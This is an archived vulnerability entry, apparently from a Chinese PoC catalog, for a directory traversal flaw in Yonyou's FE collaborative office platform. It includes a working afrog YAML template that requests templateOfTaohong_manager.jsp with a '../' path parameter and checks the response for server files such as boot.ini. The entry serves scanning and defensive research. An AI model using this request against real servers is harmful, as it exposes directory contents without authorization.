---
title: 'yonyou-fe-templateoftaohong-manager-path-traversal: 用友 FE协作办公平台 templateOfTaohong_manager.jsp 目录遍历漏洞'
cve: ''
severity: 中危
type: ''
vendor: 用友
product: yonyou fe template of taohong manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-fe-templateoftaohong-manager-path-traversal.yaml
biupoc_url: https://poc.biu.life/ti/fHjzLKCyy22CjdhKygmbT2RKvjXRVbsgkUTKCvIS2WadP5nNAGWr_LQjXyrYv55HjZxEhPqvXhiPUQ92Kc17mijlB1pyg2LIddwjuR5s-LnxGLyM2OpwCwHtIwuvvfDgOi-1kygi6MqmcOjwvpyRexiTR1PnieZaGetAtVCS1vnprl2-DUEtN_t0pOkR
references:
- https://www.cnblogs.com/pursue-security/p/17684989.html
- https://www.saury.net/1253.html
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20FE%E5%8D%8F%E4%BD%9C%E5%8A%9E%E5%85%AC%E5%B9%B3%E5%8F%B0%20templateOfTaohong_manager.jsp%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.html
- https://github.com/gmh5225/CVE-2022-HW-POC/blob/main/%E7%94%A8%E5%8F%8BFE%E5%8D%8F%E4%BD%9C%E5%8A%9E%E5%85%AC%E5%B9%B3%E5%8F%B0templateOfTaohong_manager.jsp%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86.md
- https://www.ddpoc.com/DVB-2024-6870.html
- https://github.com/li8u99/yonyou_exp_plus
- https://zhuanlan.zhihu.com/p/641441352
---

# yonyou-fe-templateoftaohong-manager-path-traversal: 用友 FE协作办公平台 templateOfTaohong_manager.jsp 目录遍历漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fHjzLKCyy22CjdhKygmbT2RKvjXRVbsgkUTKCvIS2WadP5nNAGWr_LQjXyrYv55HjZxEhPqvXhiPUQ92Kc17mijlB1pyg2LIddwjuR5s-LnxGLyM2OpwCwHtIwuvvfDgOi-1kygi6MqmcOjwvpyRexiTR1PnieZaGetAtVCS1vnprl2-DUEtN_t0pOkR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：yonyou fe template of taohong manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 FE协作办公平台 templateOfTaohong_manager.jsp文件存在目录遍历漏洞，通过漏洞攻击者可以获取目录文件等信息，导致进一步攻击"FE协作"

## PoC

```yaml
id: yonyou-fe-templateoftaohong-manager-path-traversal

info:
  name: 用友 FE协作办公平台 templateOfTaohong_manager.jsp 目录遍历漏洞
  author: zan8in
  severity: medium
  description: |
    用友 FE协作办公平台 templateOfTaohong_manager.jsp文件存在目录遍历漏洞，通过漏洞攻击者可以获取目录文件等信息，导致进一步攻击
    "FE协作"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20FE%E5%8D%8F%E4%BD%9C%E5%8A%9E%E5%85%AC%E5%B9%B3%E5%8F%B0%20templateOfTaohong_manager.jsp%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /system/mediafile/templateOfTaohong_manager.jsp?path=/../../../
    expression: response.status == 200 && response.body.bcontains(b'boot.ini')&& response.body.bcontains(b'[FE_MESSAGE_PUSH]')&& response.body.bcontains(b'[OA]')
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-fe-templateoftaohong-manager-path-traversal-用友-fe协作办公平台-templateoftaohong-manager-j.yaml`](../../pocs/2025/2025_yonyou-fe-templateoftaohong-manager-path-traversal-用友-fe协作办公平台-templateoftaohong-manager-j.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-fe-templateoftaohong-manager-path-traversal.yaml
- https://www.cnblogs.com/pursue-security/p/17684989.html
- https://www.saury.net/1253.html
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20FE%E5%8D%8F%E4%BD%9C%E5%8A%9E%E5%85%AC%E5%B9%B3%E5%8F%B0%20templateOfTaohong_manager.jsp%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.html
- https://github.com/gmh5225/CVE-2022-HW-POC/blob/main/%E7%94%A8%E5%8F%8BFE%E5%8D%8F%E4%BD%9C%E5%8A%9E%E5%85%AC%E5%B9%B3%E5%8F%B0templateOfTaohong_manager.jsp%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86.md
- https://www.ddpoc.com/DVB-2024-6870.html
- https://github.com/li8u99/yonyou_exp_plus
- https://zhuanlan.zhihu.com/p/641441352
